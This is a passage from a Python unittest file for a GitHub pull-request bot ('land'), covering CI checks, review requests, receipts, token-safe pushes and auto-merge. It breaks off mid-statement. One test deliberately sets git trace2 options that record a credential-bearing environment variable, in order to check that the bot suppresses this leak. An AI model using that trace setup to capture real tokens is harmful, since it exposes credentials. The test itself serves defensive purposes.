        self.assertNotEqual(self.fp(checks=held), self.fp(checks=held, reviews=(model.Review("cychien", "APPROVED", H),)))
        self.assertNotEqual(self.fp(checks=held), self.fp(checks=held, threads=(thread(awaits="user"),)))
        self.assertNotEqual(self.fp(checks=checks(test="pending")), self.fp(checks=checks(test="pending"), behind=True))


RECEIPT = model.FixReceipt(1, "ci", H, ("test",), ("fix(app): handle an empty cart",), (("PRRT_1", "PRRC_1"),))
RECEIPT_MESSAGE = ('land: fix round 1 of 2 (ci: test)\n\nLand-Fix-Receipt: {"answers": [["PRRT_1", "PRRC_1"]], "cause": "ci", '
                   '"failed": ["test"], "prior": "1111111111111111111111111111111111111111", "round": 1, '
                   '"tried": ["fix(app): handle an empty cart"], "v": 1}\n')


class Receipts(unittest.TestCase):
    def test_the_message_is_a_readable_subject_and_one_sorted_trailer_line(self):
        self.assertEqual(receipts.message(RECEIPT), RECEIPT_MESSAGE)
        self.assertEqual(receipts.parse(R1, RECEIPT_MESSAGE), model.PushedReceipt(R1, RECEIPT))

    def test_a_trailer_that_does_not_parse_still_counts_and_no_trailer_is_no_receipt(self):
        self.assertEqual(receipts.parse(R1, "land: fix round 9\n\nLand-Fix-Receipt: {broken\n"), model.PushedReceipt(R1, None))
        self.assertEqual(receipts.parse(R1, 'x\n\nLand-Fix-Receipt: {"v": 2, "round": 1}\n'), model.PushedReceipt(R1, None))
        self.assertIsNone(receipts.parse(R1, "fix(app): mention Land-Fix-Receipt: in prose\n"))

    def test_a_local_receipt_is_reused_only_for_the_same_round_and_head(self):
        self.assertTrue(receipts.is_receipt_for(RECEIPT_MESSAGE, H, 1))
        self.assertFalse(receipts.is_receipt_for(RECEIPT_MESSAGE, H, 2))
        self.assertFalse(receipts.is_receipt_for(RECEIPT_MESSAGE, P, 1))
        self.assertFalse(receipts.is_receipt_for("fix(app): x\n", H, 1))


def check_run(name, status="COMPLETED", conclusion="SUCCESS", event="pull_request", job=70):
    return {"__typename": "CheckRun", "name": name, "status": status, "conclusion": conclusion, "databaseId": job,
            "detailsUrl": f"https://x/job/{job}", "checkSuite": {"app": {"slug": "github-actions"}, "workflowRun": {"event": event}}}


def suite(status="COMPLETED", app="github-actions"):
    return {"status": status, "app": {"slug": app}, "workflowRun": {"event": "pull_request"} if app == "github-actions" else None}


def head_commit(rollup, suites):
    return {"statusCheckRollup": {"contexts": {"nodes": rollup}}, "checkSuites": {"nodes": suites}}


class Checks(unittest.TestCase):
    def test_a_required_check_the_rollup_lacks_is_pending_while_any_run_is_unfinished(self):
        found = github.parse_checks(head_commit([check_run("land/policy", event="pull_request_target", job=9)],
                                                [suite("IN_PROGRESS"), suite()]), ("test",))
        self.assertEqual(found, (model.Check("test", model.CheckState.PENDING, missing=True),
                                 model.Check("land/policy", model.CheckState.PASSED, "https://x/job/9", 9)))

    def test_it_is_red_once_every_actions_run_finished_and_the_verdict_reported_whatever_other_apps_do(self):
        found = github.parse_checks(head_commit([check_run("land/policy", event="pull_request_target", job=9)],
                                                [suite(), suite("QUEUED", app="vercel")]), ("test",))
        self.assertEqual(found[0], model.Check("test", model.CheckState.FAILED, missing=True))

    def test_only_a_pull_request_target_run_is_the_verdict_and_one_red_report_outweighs_a_green_one(self):
        found = github.parse_checks(head_commit([check_run("land/policy", event="pull_request_review", job=8), check_run("test")],
                                                [suite()]), ("test",))
        self.assertEqual(found, (model.Check("test", model.CheckState.PASSED, "https://x/job/70", 70),
                                 model.Check("land/policy", model.CheckState.PENDING, missing=True)))
        found = github.parse_checks(head_commit([check_run("test", conclusion="FAILURE", job=1), check_run("test", job=2),
                                                 {"__typename": "StatusContext", "context": "deploy", "state": "PENDING", "targetUrl": None}],
                                                [suite()]), ("test", "deploy"))
        self.assertEqual(found[:2], (model.Check("test", model.CheckState.FAILED, "https://x/job/1", 1),
                                     model.Check("deploy", model.CheckState.PENDING)))


class BootChecks(unittest.TestCase):
    def test_preview_boot_is_the_land_apps_newest_report(self):
        def boot(job, conclusion="SUCCESS"):
            return {**check_run("preview/boot", conclusion=conclusion, job=job), "checkSuite": {"app": {"slug": "cychien-land"}}}
        verdict = check_run("land/policy", event="pull_request_target", job=9)
        found = github.parse_checks(head_commit([boot(3, "FAILURE"), boot(5), verdict], [suite()]), ("preview/boot",), "cychien-land")
        self.assertEqual(found[0], model.Check("preview/boot", model.CheckState.PASSED, "https://x/job/5"))
        found = github.parse_checks(head_commit([boot(5), boot(6, "FAILURE"), verdict], [suite()]), ("preview/boot",), "cychien-land")
        self.assertEqual(found[0].state, model.CheckState.FAILED)
        unknown = github.parse_checks(head_commit([boot(5), verdict], [suite()]), ("preview/boot",))
        self.assertEqual(unknown[0], model.Check("preview/boot", model.CheckState.FAILED, missing=True))

    def test_an_actions_preview_boot_never_counts(self):
        verdict = check_run("land/policy", event="pull_request_target", job=9)
        for event in ("pull_request_target", "pull_request"):
            actions = check_run("preview/boot", event=event, job=5)
            with self.subTest(event=event):
                self.assertEqual(github.parse_checks(head_commit([actions, verdict], [suite()]), ("preview/boot",), "cychien-land")[0],
                                 model.Check("preview/boot", model.CheckState.FAILED, missing=True))


class RateLimit(unittest.TestCase):
    def test_a_spent_rate_limit_is_a_wait_never_work_for_the_agent(self):
        for answer in ((200, {"errors": [{"type": "RATE_LIMITED", "message": "API rate limit already exceeded for installation ID 1."}]}),
                       (403, {"message": "API rate limit exceeded for installation ID 1."}), (429, {"message": "slow down"})):
            send, _ = fake_send([answer])
            bot = github.Bot(SITE, gateway=minted("ghs_r"), send=send)
            with self.assertRaises(github.GitHubError) as caught:
                bot.graphql("read", "query { viewer { login } }", {})
            self.assertTrue(caught.exception.transient, answer)
        send, _ = fake_send([(200, {"errors": [{"type": "NOT_FOUND", "message": "no such pull request"}]})])
        with self.assertRaises(github.GitHubError) as caught:
            github.Bot(SITE, gateway=minted("ghs_r"), send=send).graphql("read", "query { viewer { login } }", {})
        self.assertFalse(caught.exception.transient)


class ReviewWanted(unittest.TestCase):
    def node(self, conclusion="FAILURE", message=H, title=None):
        run = {**check_run("land/policy", conclusion=conclusion, event="pull_request_target", job=9),
               "annotations": {"nodes": [{"title": title or policy.REVIEW_WANTED, "message": message}]}}
        return {**head_commit([check_run("test"), run], [suite()]), "oid": H}

    def test_a_red_verdict_on_this_head_that_waits_for_a_review_says_so_and_nothing_else_does(self):
        verdict = lambda commit: github.parse_checks(commit, ("test",))[1].wants_review
        self.assertTrue(verdict(self.node()))
        self.assertFalse(verdict(self.node(message=P)))
        self.assertFalse(verdict(self.node(conclusion="SUCCESS")))
        self.assertFalse(verdict(self.node(title="something else")))
        self.assertFalse(github.parse_checks(self.node(), ("test",))[0].wants_review)

    def test_an_approval_github_moved_to_the_head_does_not_stop_the_review_request_the_verdict_waits_for(self):
        moved = (model.Review("cychien", "APPROVED", H),)
        red = (model.Check("test", model.CheckState.PASSED), model.Check("land/policy", model.CheckState.FAILED, wants_review=True))
        held = snap(files=("design/a.css",), checks=red, reviews=moved)
        self.assertEqual(planned(held).actions, (model.RequestReview(("cychien",)),))
        trusted = snap(files=("design/a.css",), checks=(red[0], model.Check("land/policy", model.CheckState.FAILED)), reviews=moved)
        self.assertEqual(planned(trusted).actions, ())

    def test_an_approval_given_after_the_waiting_verdicts_run_started_is_not_asked_again(self):
        waiting = (model.Check("test", model.CheckState.PASSED),
                   model.Check("land/policy", model.CheckState.FAILED, wants_review=True, at="2026-12-14T07:43:00Z"))
        approved = lambda at: snap(files=("design/a.css",), checks=waiting, reviews=(model.Review("cychien", "APPROVED", H, at),))
        self.assertEqual(planned(approved("2026-12-14T07:48:21Z")).actions, ())
        self.assertEqual(planned(approved("2026-12-14T07:42:00Z")).actions, (model.RequestReview(("cychien",)),))
        self.assertEqual(planned(approved(None)).actions, (model.RequestReview(("cychien",)),))

    def test_the_snapshot_carries_when_the_verdict_run_started_and_when_each_review_was_given(self):
        node = pr_node()
        node["latestOpinionatedReviews"] = {"nodes": [{"id": "PRR_1", "author": {"login": "cychien"}, "state": "APPROVED",
                                                       "submittedAt": "2026-12-14T07:48:21Z", "commit": {"oid": H}}]}
        s = github.parse_snapshot(SITE, node, ("test",), "cychien-land[bot]")
        self.assertEqual(s.reviews, (model.Review("cychien", "APPROVED", H, "2026-12-14T07:48:21Z"),))

    def test_the_relay_and_the_policy_name_the_same_annotation(self):
        ts = (ROOT / "services" / "relay" / "src" / "github.ts").read_text()
        self.assertEqual(re.search(r'REVIEW_WANTED = "([^"]+)"', ts).group(1), policy.REVIEW_WANTED)


def pr_node():
    preview = '<!-- land:preview v1 {"head": "' + H + '", "paths": ["/blog/x"], "url": "https://p.example/1"} -->'
    return {
        "id": "PR_1", "number": 12, "state": "OPEN", "title": "feat(app): add x", "mergedAt": None,
        "body": f"## Scope\n\nx\n\n## Preview\n\n{preview}\nBuilt from 111111111111:\n",
        "author": {"login": "cychien-land", "__typename": "Bot"}, "headRefName": "feat-x", "baseRefName": "main", "headRefOid": H,
        "mergeable": "MERGEABLE", "mergeStateStatus": "BEHIND", "autoMergeRequest": {"enabledAt": "2026-12-01T10:00:00Z"},
        "labels": {"nodes": [{"name": "land:no-review"}]},
        "files": {"totalCount": 1, "nodes": [{"path": "design/a.css", "changeType": "MODIFIED"}]},
        "commits": {"totalCount": 2, "nodes": [{"commit": {"oid": P, "message": "feat(app): add x"}},
                                               {"commit": {"oid": R1, "message": RECEIPT_MESSAGE}}]},
        "head": {"nodes": [{"commit": head_commit([check_run("test"), check_run("land/policy", conclusion="FAILURE",
                                                                                event="pull_request_target", job=9)], [suite()])}]},
        "reviewThreads": {"nodes": [
            {"id": "PRRT_1", "isResolved": False, "path": "src/a.py", "line": 3,
             "comments": {"nodes": [{"id": "PRRC_1", "author": {"login": "cychien", "__typename": "User"}, "body": "use a set"}]}},
            {"id": "PRRT_2", "isResolved": False, "path": None, "line": None,
             "comments": {"nodes": [{"id": "PRRC_2", "author": {"login": "cychien-land", "__typename": "Bot"}, "body": "Kept on purpose."}]}},
            {"id": "PRRT_3", "isResolved": True, "path": "a", "line": 1, "comments": {"nodes": []}}]},
        "latestOpinionatedReviews": {"nodes": [{"id": "PRR_2", "author": {"login": "cychien"}, "state": "CHANGES_REQUESTED",
                                                "commit": {"oid": P}}]},
        "reviews": {"nodes": [
            {"id": "PRR_1", "author": {"login": "cychien", "__typename": "User"}, "state": "COMMENTED", "body": "", "submittedAt": "2026-12-01T09:00:00Z"},
            {"id": "PRR_2", "author": {"login": "cychien", "__typename": "User"}, "state": "CHANGES_REQUESTED", "body": "", "submittedAt": "2026-12-01T09:30:00Z"},
            {"id": "PRR_3", "author": {"login": "friend", "__typename": "User"}, "state": "COMMENTED", "body": "nice", "submittedAt": "2026-12-01T09:40:00Z"},
            {"id": "PRR_4", "author": {"login": "linter", "__typename": "Bot"}, "state": "COMMENTED", "body": "lint ok", "submittedAt": "2026-12-01T09:41:00Z"}]},
        "reviewRequests": {"nodes": [{"requestedReviewer": {"login": "cychien"}}, {"requestedReviewer": {}}]},
        "comments": {"nodes": [
            {"id": "IC_1", "author": {"login": "cychien", "__typename": "User"}, "body": "rename it", "createdAt": "2026-12-01T09:50:00Z"},
            {"id": "IC_2", "author": {"login": "cychien-land", "__typename": "Bot"},
             "body": '<!-- land:journal v1 {"kind": "replied", "to": ["IC_0"]} -->\nanswer', "createdAt": "2026-12-01T09:55:00Z"},
            {"id": "IC_3", "author": {"login": "vercel", "__typename": "Bot"}, "body": "deployed", "createdAt": "2026-12-01T09:56:00Z"}]},
    }


class Snapshot(unittest.TestCase):
    def test_the_snapshot_query_parses_into_the_domain_with_every_decision_in_one_place(self):
        got = github.parse_snapshot(SITE, pr_node(), ("test",), "cychien-land[bot]")
        self.assertEqual(got, model.Snapshot(
            ref=REF, state=model.PRState.OPEN, title="feat(app): add x", body=pr_node()["body"], branch="feat-x", base="main",
            author="cychien-land[bot]", head=H, receipts=(model.PushedReceipt(R1, RECEIPT),), conflicting=False, behind=True, armed=True,
            labels=frozenset({"land:no-review"}), files=("design/a.css",),
            checks=(model.Check("test", model.CheckState.PASSED, "https://x/job/70", 70),
                    model.Check("land/policy", model.CheckState.FAILED, "https://x/job/9", 9)),
            threads=(model.Thread("PRRT_1", "src/a.py", 3, False, "PRRC_1", "agent", "cychien", "use a set"),
                     model.Thread("PRRT_2", None, None, False, "PRRC_2", "user", "cychien-land[bot]", "Kept on purpose.")),
            feedback=(model.Feedback("PRR_2", "cychien", "2026-12-01T09:30:00Z", "(changes requested, no comment)"),
                      model.Feedback("PRR_3", "friend", "2026-12-01T09:40:00Z", "nice"),
                      model.Feedback("IC_1", "cychien", "2026-12-01T09:50:00Z", "rename it")),
            reviews=(model.Review("cychien", "CHANGES_REQUESTED", P),), review_requested=frozenset({"cychien"}),
            journal=(model.Replied(("IC_0",)),), merged_at=None,
            subjects=frozenset({"feat(app): add x", "land: fix round 1 of 2 (ci: test)"}),
            oids=frozenset(n["commit"]["oid"] for n in pr_node()["commits"]["nodes"])))

    def test_a_round_in_the_journal_counts_once_per_head_it_answered_beside_an_older_receipt_commit(self):
        text = github.journal_text(model.Round(RECEIPT, R2))
        self.assertEqual(github.journal_entry(text + "\nFix round 1 of 2"), model.Round(RECEIPT, R2))
        node = pr_node()
        bot_comment = {"id": "IC_9", "author": {"login": "cychien-land", "__typename": "Bot"}, "body": text, "createdAt": "2026-12-01T11:00:00Z"}
        again = {**bot_comment, "id": "IC_10"}
        later = {**bot_comment, "id": "IC_11", "body": github.journal_text(model.Round(dataclasses.replace(RECEIPT, round=2, prior=R2), R1))}
        node["comments"]["nodes"] += [bot_comment, again, later]
        got = github.parse_snapshot(SITE, node, ("test",), "cychien-land[bot]")
        self.assertEqual(got.receipts, (model.PushedReceipt(R1, RECEIPT), model.PushedReceipt(R1, dataclasses.replace(RECEIPT, round=2, prior=R2), journalled=True)))
        broken = github.rounds_of((model.PushedReceipt("x", None), model.PushedReceipt("y", None)), ())
        self.assertEqual(len(broken), 2)

    def test_a_null_node_the_token_may_not_see_is_skipped_in_every_connection(self):
        node = pr_node()
        for path in (("commits",), ("reviewThreads",), ("latestOpinionatedReviews",), ("reviews",), ("comments",), ("labels",),
                     ("files",), ("reviewRequests",)):
            node[path[0]]["nodes"].append(None)
        commit = node["head"]["nodes"][0]["commit"]
        commit["checkSuites"]["nodes"].insert(0, None)
        commit["statusCheckRollup"]["contexts"]["nodes"].append(None)
        self.assertEqual(github.parse_snapshot(SITE, node, ("test",), "cychien-land[bot]"),
                         github.parse_snapshot(SITE, pr_node(), ("test",), "cychien-land[bot]"))

    def test_journal_marks_round_trip_and_anything_else_is_not_an_entry(self):
        for entry in (model.BypassRecorded("這次不用給我 review"), model.BypassRecorded("/no-preview", "preview"), model.Replied(("IC_1", "PRR_2")), model.Parked(H)):
            self.assertEqual(github.journal_entry(github.journal_text(entry) + "\nfor people"), entry)
        self.assertEqual(github.journal_text(model.Parked(H)), '<!-- land:journal v1 {"head": "' + H + '", "kind": "parked"} -->')
        for body in ("plain comment", '<!-- land:journal v1 {"kind": "other"} -->', "<!-- land:journal v1 {nope -->"):
            self.assertIsNone(github.journal_entry(body))

    def test_a_quoted_html_comment_stays_inside_the_journal_mark_and_shows_as_typed(self):
        quoted = "[IC_1] cychien: change `<!-- a -->` to `<!-- b -->` & cc @octocat #12 *now*"
        entry = model.Round(dataclasses.replace(RECEIPT, cause="review", failed=(quoted,)), R1)
        text = github.journal_text(entry)
        self.assertEqual(text.count("-->"), 1)
        self.assertTrue(text.endswith(" -->"))
        self.assertIn("change `\\u003c!-- a --\\u003e` to `\\u003c!-- b --\\u003e` \\u0026 cc", text)
        self.assertEqual(github.journal_entry(text), entry)
        self.assertEqual(github.literal(quoted + "\n  next line"),
                         "\\[IC\\_1\\] cychien: change \\`\\<\\!-- a --\\>\\` to \\`\\<\\!-- b --\\>\\` \\& cc \\@octocat \\#12 \\*now\\* next line")


def fake_send(answers):
    calls = []

    def send(method, url, headers, data, timeout):
        calls.append((method, url, json.loads(data) if data else None, headers.get("Authorization")))
        status, body = answers.pop(0)
        return status, {"Content-Type": "application/json"}, json.dumps(body)

    return send, calls


def minted(*tokens):
    return gateway_module([{"token": t, "expires_at": "2099-01-01T00:00:00Z", "bot": "cychien-land[bot]"} for t in tokens])


class BotWrites(unittest.TestCase):
    def test_the_token_reaches_git_only_through_the_childs_environment_and_never_its_argv_or_output(self):
        seen = []

        def run(argv, env=None, **kwargs):
            seen.append((argv, env))
            return subprocess.CompletedProcess(argv, 1, "", "fatal: auth failed for ghs_secret")

        bot = github.Bot(SITE, gateway=minted("ghs_secret"), run=run)
        with self.assertRaises(github.GitHubError) as caught:
            bot.push("/w", "feat-x", H, "main")
        argv, env = seen[0]
        self.assertEqual(argv, ["git", "-C", "/w", "push", "--quiet", "--no-verify", "https://github.com/cychien/site.git", f"{H}:refs/heads/feat-x"])
        keys = ("GIT_TERMINAL_PROMPT", "GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_CONFIG_VALUE_0", "GIT_CONFIG_KEY_1", "GIT_CONFIG_VALUE_1")
        self.assertEqual({k: env[k] for k in keys}, {
            "GIT_TERMINAL_PROMPT": "0", "GIT_CONFIG_COUNT": "2", "GIT_CONFIG_KEY_0": "credential.helper", "GIT_CONFIG_VALUE_0": "",
            "GIT_CONFIG_KEY_1": "http.https://github.com/.extraheader", "GIT_CONFIG_VALUE_1": "AUTHORIZATION: basic eC1hY2Nlc3MtdG9rZW46Z2hzX3NlY3JldA=="})
        self.assertEqual(str(caught.exception), "git push of feat-x: fatal: auth failed for <token>")

    def test_a_rewritten_layer_is_pushed_with_a_lease_on_the_head_it_replaces_and_never_the_default_branch(self):
        seen = []

        def run(argv, env=None, **kwargs):
            seen.append(argv)
            return subprocess.CompletedProcess(argv, 0, "", "")

        bot = github.Bot(SITE, gateway=minted("ghs_secret"), run=run)
        bot.push("/w", "feat-x", P, "main", lease=H)
        self.assertEqual(seen[0], ["git", "-C", "/w", "push", "--quiet", "--no-verify", f"--force-with-lease=refs/heads/feat-x:{H}",
                                   "https://github.com/cychien/site.git", f"{P}:refs/heads/feat-x"])
        with self.assertRaises(github.GitHubError):
            bot.push("/w", "main", P, "main", lease=H)
        self.assertEqual(len(seen), 1)

    def test_no_git_trace_a_users_config_turns_on_can_record_the_pushs_credential(self):
        with tempfile.TemporaryDirectory() as tmp:
            trace = pathlib.Path(tmp) / "trace.json"
            config = pathlib.Path(tmp) / "gitconfig"
            config.write_text(f"[trace2]\n\teventTarget = {trace}\n\tenvVars = GIT_CONFIG_VALUE_1\n\tconfigParams = http.*\n")
            env = github.push_env("ghs_secret") | {"GIT_CONFIG_GLOBAL": str(config)}
            done = subprocess.run(["git", "-C", tmp, "version"], env=env, capture_output=True, text=True)
            self.assertEqual(done.returncode, 0)
            self.assertFalse(trace.exists())
            loud = {k: v for k, v in env.items() if k not in github.SILENT_TRACES}
            subprocess.run(["git", "-C", tmp, "version"], env=loud, capture_output=True, text=True)
            self.assertIn("eC1hY2Nlc3MtdG9rZW46Z2hzX3NlY3JldA", trace.read_text())

    def test_the_branch_in_the_head_filter_is_url_encoded(self):
        send, calls = fake_send([(200, [{"number": 7, "state": "open", "merged_at": None, "head": {"sha": H}, "user": {"login": "cychien-land[bot]"}}])])
        found = github.Bot(SITE, gateway=minted("ghs_r"), send=send).find("feature+followup")
        self.assertEqual(calls[0][1], "https://api.github.com/repos/cychien/site/pulls?state=all&head=cychien%3Afeature%2Bfollowup"
                                      "&sort=created&direction=desc&per_page=5")
        self.assertEqual(found, github.Found(model.PRRef(SITE, 7), model.PRState.OPEN, H, "cychien-land[bot]"))

    def test_opening_adopts_an_existing_pull_request_only_when_the_bot_opened_it(self):
        exists = (422, {"message": "Validation Failed", "errors": [{"message": "A pull request already exists"}]})
        owners = (200, [{"number": 7, "state": "open", "merged_at": None, "head": {"sha": H}, "user": {"login": "cychien"}}])
        send, calls = fake_send([exists, owners])
        with self.assertRaisesRegex(github.GitHubError, "was opened by cychien, not by cychien-land\\[bot\\]; land adopts only its own"):
            github.Bot(SITE, gateway=minted("ghs_w", "ghs_r"), send=send).open("feat-x", "main", "feat(app): x", "## Scope\n\nx")
        self.assertEqual([c[0] for c in calls], ["POST", "GET"])
        bots = (200, [{"number": 7, "state": "open", "merged_at": None, "head": {"sha": H}, "user": {"login": "cychien-land[bot]"}}])
        send, calls = fake_send([exists, bots, (200, {})])
        opened = github.Bot(SITE, gateway=minted("ghs_w", "ghs_r"), send=send).open("feat-x", "main", "feat(app): x", "## Scope\n\nx")
        self.assertEqual((opened, calls[2][:3]), (github.Opened(model.PRRef(SITE, 7), False),
                                                  ("PATCH", "https://api.github.com/repos/cychien/site/pulls/7", {"title": "feat(app): x", "body": "## Scope\n\nx"})))

    def test_receipts_past_the_snapshots_window_of_100_commits_still_count(self):
        node = pr_node()
        node["commits"]["totalCount"] = 102
        old_receipt = 'land: fix round 1 of 2 (ci: test)\n\nLand-Fix-Receipt: {"answers": [], "cause": "ci", "failed": ["test"], ' \
                      '"prior": "' + P + '", "round": 1, "tried": ["fix(app): a"], "v": 1}\n'
        listed = [{"sha": R2, "commit": {"message": old_receipt}}] + [{"sha": f"{i:040x}", "commit": {"message": "x"}} for i in range(99)] + \
            [{"sha": P, "commit": {"message": "feat(app): add x"}}, {"sha": R1, "commit": {"message": RECEIPT_MESSAGE}}]
        send, calls = fake_send([(200, {"data": {"repository": {"pullRequest": node}}}), (200, listed[:100]), (200, listed[100:])])
        got = github.Bot(SITE, gateway=minted("ghs_r"), send=send).snapshot(12, ("test",))
        self.assertEqual([c[1].split("/repos/cychien/site/")[-1] for c in calls[1:]],
                         ["pulls/12/commits?per_page=100&page=1", "pulls/12/commits?per_page=100&page=2"])
        self.assertEqual(got.receipts, (receipt(1, R2, tried=("fix(app): a",)), model.PushedReceipt(R1, RECEIPT)))
        self.assertTrue(steward.classify(dataclasses.replace(got, checks=checks(test="failed")), SITE_CONFIG).must_park)

    def test_commits_newer_than_the_snapshots_head_are_cut_and_a_window_that_falls_short_parks(self):
        window = [{"oid": P, "message": "feat(app): add x"}, {"oid": H, "message": RECEIPT_MESSAGE}]
        newer = {"oid": R2, "message": RECEIPT_MESSAGE}
        self.assertEqual(github.merge_commits(H, [{"oid": R1, "message": "a"}, window[0], window[1], newer], window),
                         [{"oid": R1, "message": "a"}, window[0], window[1]])
        node = pr_node()
        node["commits"]["totalCount"] = 360
        listed = [{"oid": f"{i:040x}", "message": "x"} for i in range(250)]
        got = github.parse_snapshot(SITE, node, ("test",), "cychien-land[bot]", commits=github.merge_commits(H, listed, window))
        self.assertEqual(got.receipts, (model.PushedReceipt(H, RECEIPT), model.PushedReceipt("", None)))
        node["commits"]["totalCount"] = 252
        got = github.parse_snapshot(SITE, node, ("test",), "cychien-land[bot]", commits=github.merge_commits(H, listed, window))
        self.assertEqual(got.receipts, (model.PushedReceipt(H, RECEIPT),))

    def test_only_the_apps_own_login_is_the_bot_and_a_missing_author_is_nobody(self):
        self.assertEqual([github.identity(a) for a in ({"login": "cychien-land", "__typename": "Bot"}, {"login": "cychien-land", "__typename": "User"},
                                                       {"login": "cychien-land[bot]", "__typename": "Bot"}, None, {"login": None})],
                         ["cychien-land[bot]", "cychien-land", "cychien-land[bot]", "", ""])
        node = pr_node()
        node["author"] = {"login": "cychien-land", "__typename": "User"}
        node["comments"]["nodes"][1]["author"] = {"login": "cychien-land", "__typename": "User"}
        got = github.parse_snapshot(SITE, node, ("test",), "cychien-land[bot]")
        self.assertEqual((got.author, got.journal), ("cychien-land", ()))
        same_slug = (200, [{"number": 7, "state": "open", "merged_at": None, "head": {"sha": H}, "user": {"login": "cychien-land", "type": "User"}}])
        send, calls = fake_send([(422, {"message": "Validation Failed"}), same_slug])
        with self.assertRaisesRegex(github.GitHubError, "was opened by cychien-land, not by cychien-land\\[bot\\]"):
            github.Bot(SITE, gateway=minted("ghs_w", "ghs_r"), send=send).open("feat-x", "main", "feat(app): x", "## Scope\n\nx")
        ghost = (200, [{"number": 3, "state": "closed", "merged_at": None, "head": {"sha": H}, "user": None}])
        send, _ = fake_send([ghost])
        self.assertEqual(github.Bot(SITE, gateway=minted("ghs_r"), send=send).find("old"),
                         github.Found(model.PRRef(SITE, 3), model.PRState.CLOSED, H, ""))

    def test_the_default_branch_and_refs_are_never_pushed(self):
        bot = github.Bot(SITE, gateway=minted(), run=lambda *a, **k: self.fail("git ran"))
        for branch in ("main", "", "refs/heads/x"):
            with self.assertRaises(github.GitHubError):
                bot.push("/w", branch, H, "main")

    def test_U1_arm_enables_squash_auto_merge_for_the_expected_head_and_merges_only_when_github_could_merge_right_now(self):
        node = (200, {"data": {"repository": {"pullRequest": {"id": "PR_1"}}}})
        clean = (200, {"data": None, "errors": [{"message": "Pull request Pull request is in clean status"}]})
        send, calls = fake_send([node, (200, {"data": {}})])
        self.assertEqual(github.Bot(SITE, gateway=minted("ghs_r", "ghs_w"), send=send).arm(12, H, True), "armed")
        self.assertEqual([(c[0], c[1], c[2]["variables"], c[3]) for c in calls], [
            ("POST", "https://api.github.com/graphql", {"owner": "cychien", "name": "site", "number": 12}, "Bearer ghs_r"),
            ("POST", "https://api.github.com/graphql", {"id": "PR_1", "head": H}, "Bearer ghs_w")])
        self.assertIn("enablePullRequestAutoMerge(input: {pullRequestId: $id, mergeMethod: SQUASH, expectedHeadOid: $head})", calls[1][2]["query"])

        send, calls = fake_send([node, clean, (200, {"data": {"mergePullRequest": {"pullRequest": {"merged": True}}}})])
        self.assertEqual(github.Bot(SITE, gateway=minted("ghs_r", "ghs_w"), send=send).arm(12, H, True), "merged")
        self.assertEqual([(c[2]["variables"], c[3]) for c in calls[1:]], [({"id": "PR_1", "head": H}, "Bearer ghs_w")] * 2)
        self.assertIn("mergePullRequest(input: {pullRequestId: $id, mergeMethod: SQUASH, expectedHeadOid: $head})", calls[2][2]["query"])

        not_allowed = (200, {"data": None, "errors": [{"message": "Pull request Auto merge is not allowed for this repository"}]})
        send, calls = fake_send([node, not_allowed])
        with self.assertRaisesRegex(github.GitHubError, "^GraphQL: Pull request Auto merge is not allowed for this repository$"):
            github.Bot(SITE, gateway=minted("ghs_r", "ghs_w"), send=send).arm(12, H, True)
        self.assertEqual(len(calls), 2)

    def test_U2_githubs_refusal_of_the_merge_is_reported_and_never_retried(self):
        node = (200, {"data": {"repository": {"pullRequest": {"id": "PR_1"}}}})
        clean = (200, {"data": None, "errors": [{"message": "Pull request Pull request is in clean status"}]})
        moved = (200, {"data": None, "errors": [{"message": "Head branch was modified. Review and try the merge again."}]})
        send, calls = fake_send([node, clean, moved])
        with self.assertRaises(github.GitHubError) as caught:
            github.Bot(SITE, gateway=minted("ghs_r", "ghs_w"), send=send).arm(12, H, True)
        self.assertEqual(str(caught.exception), "GitHub would not arm auto-merge on pull request 12 because it could merge right now, and "
                                                "refused to merge 111111111111: GraphQL: Head branch was modified. Review and try the merge again.")
        self.assertEqual(len(calls), 3)

    def test_U2_a_pull_request_marked_not_ready_is_never_merged_while_github_may_still_hold_the_verdict_before_the_mark(self):
        not_ready = "## Scope\n\nx\n\n## Not ready to merge\n\n- R1: blocked\n"
        request = steward.Request(title="feat(app): add x", body=not_ready)
        self.assertEqual(planned(snap(armed=False), request=request).actions,
                         (model.EditPR("feat(app): add x", not_ready), model.Arm(H, merge_if_clean=False)))
        self.assertEqual(planned(snap(armed=False, labels=frozenset({"do not merge"}))).actions, (model.Arm(H, merge_if_clean=False),))
        marked_preview = "## Scope\n\nx\n\n## Preview\n\nhttps://preview.example/x\n\n##\tNot ready to merge\n"
        rescoped = steward.Request(title="feat(app): add x", body="## Scope\n\ny\n")
        self.assertEqual(planned(snap(armed=False, body=marked_preview), request=rescoped).actions[-1], model.Arm(H, merge_if_clean=False))
        node = (200, {"data": {"repository": {"pullRequest": {"id": "PR_1"}}}})
        clean = (200, {"data": None, "errors": [{"message": "Pull request Pull request is in clean status"}]})
        send, calls = fake_send([node, clean])
        with self.assertRaisesRegex(github.GitHubError, "^GitHub will not arm auto-merge on pull request 12 because it could merge right now, "
                                                        "and its description or a label says it is not ready to merge, so land asks for no merge; "
                                                        "run next again once land/policy has judged it$"):
            github.Bot(SITE, gateway=minted("ghs_r", "ghs_w"), send=send).arm(12, H, False)
        self.assertEqual(len(calls), 2)

        send, calls = fake_send([node, clean, (200, {"data": {"mergePullRequest": {"pullRequest": {"merged": False}}}})])
        with self.assertRaisesRegex(github.GitHubError, "^GitHub accepted the merge of pull request 12 at 111111111111 but reports it not merged$"):
            github.Bot(SITE, gateway=minted("ghs_r", "ghs_w"), send=send).arm(12, H, True)
        self.assertEqual(len(calls), 3)

    def test_an_update_branch_whose_head_moved_is_left_to_the_next_snapshot(self):
        send, calls = fake_send([(422, {"message": "expected head sha didn't match current head ref"})])
        github.Bot(SITE, gateway=minted("ghs_w"), send=send).update_branch(12, H)
        self.assertEqual(calls, [("PUT", "https://api.github.com/repos/cychien/site/pulls/12/update-branch", {"expected_head_sha": H}, "Bearer ghs_w")])

    def test_park_disarms_comments_drops_the_waiver_labels_and_then_requests_the_owner(self):
        s = snap(checks=checks(test="failed"), receipts=(receipt(1, R1, tried=("fix(app): a",)), model.PushedReceipt(R2, None)),
                 labels=frozenset({"land:no-review", "land:no-preview"}))
        send, calls = fake_send([(200, {"data": {"repository": {"pullRequest": {"id": "PR_1"}}}}), (200, {"data": {}}),
                                 (201, {}), (201, {}), (200, {}), (200, {}), (200, {})])
        github.Bot(SITE, gateway=minted("ghs_r", "ghs_w"), send=send).park(s, model.Park(("test",), s.receipts, ("cychien",)))
        self.assertEqual([(c[0], c[1].split("/repos/cychien/site/")[-1]) for c in calls[1:]], [
